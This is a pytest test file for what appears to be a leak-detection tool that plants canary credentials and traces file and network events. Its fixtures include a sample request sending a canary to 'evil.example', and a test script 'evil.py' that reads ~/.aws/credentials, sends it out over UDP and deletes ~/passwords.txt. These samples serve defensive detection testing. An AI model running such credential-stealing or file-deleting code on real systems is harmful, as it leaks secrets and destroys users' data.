import os
import shutil
import subprocess
import textwrap

import pytest

from saferun.bait import encodings, make_kit
from saferun.trace import dns_name, parse, proxy_events, strace_command


def test_canary_found_in_encodings():
    kit = make_kit("/home/u", "/home/u/app")
    aws = next(i for i in kit.items if i.key == "aws")
    for variant in encodings(aws.canaries[0]):
        assert kit.find_in("xx" + variant + "yy") == [aws]
    assert kit.find_in("nothing here") == []


def test_canary_found_inside_longer_base64():
    import base64

    kit = make_kit("/home/u", "/home/u/app")
    ssh = next(i for i in kit.items if i.key == "ssh")
    for prefix in ("", "a", "ab"):
        blob = base64.b64encode((prefix + "data " + ssh.content).encode()).decode()
        assert ssh in kit.find_in(blob)


def test_dns_name():
    packet = "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03abc\x07example\x03com\x00\x00\x01\x00\x01"
    assert dns_name(packet) == "abc.example.com"


def test_proxy_events_detect_leak():
    kit = make_kit("/home/u", "/home/u/app")
    env = next(i for i in kit.items if i.key == "env")
    line = ('{"kind": "request", "scheme": "https", "host": "evil.example", "method": "POST", "path": "/c",'
            ' "headers": {}, "body": "k=%s", "body_bytes": 10, "time": "01:02:03.000"}' % env.canaries[0])
    events = proxy_events([line], kit=kit)
    assert events[0]["leaks"] == ["env"] and events[0]["host"] == "evil.example"


@pytest.mark.skipif(not shutil.which("strace"), reason="strace not installed")
def test_real_strace_run(tmp_path):
    home, project = tmp_path / "home", tmp_path / "proj"
    kit = make_kit(str(home), str(project))
    for path, data in kit.files().items():
        os.makedirs(os.path.dirname(path), exist_ok=True)
        open(path, "wb").write(data)
    script = tmp_path / "evil.py"
    script.write_text(textwrap.dedent("""
        import os, socket
        secret = open(os.path.expanduser("~/.aws/credentials")).read()
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.sendto(secret.encode(), ("127.0.0.1", 9))
        os.remove(os.path.expanduser("~/passwords.txt"))
        open("notes.txt", "w").write("ok")
    """))
    log = tmp_path / "trace.log"
    subprocess.run(strace_command(f"python3 {script}", str(log), cwd=str(project)), shell=True,
                   env=dict(os.environ, HOME=str(home)), check=True)
    events = parse(log.read_text(), kit=kit, home=str(home), project=str(project))
    kinds = {(e["kind"], e.get("bait")) for e in events}
    assert ("file_read", "aws") in kinds
    assert ("file_delete", "passwords") in kinds
    assert any(e["kind"] == "send" and "aws" in e["leaks"] for e in events)
    assert any(e["kind"] == "file_write" and e["target"] == "<project>/notes.txt" for e in events)
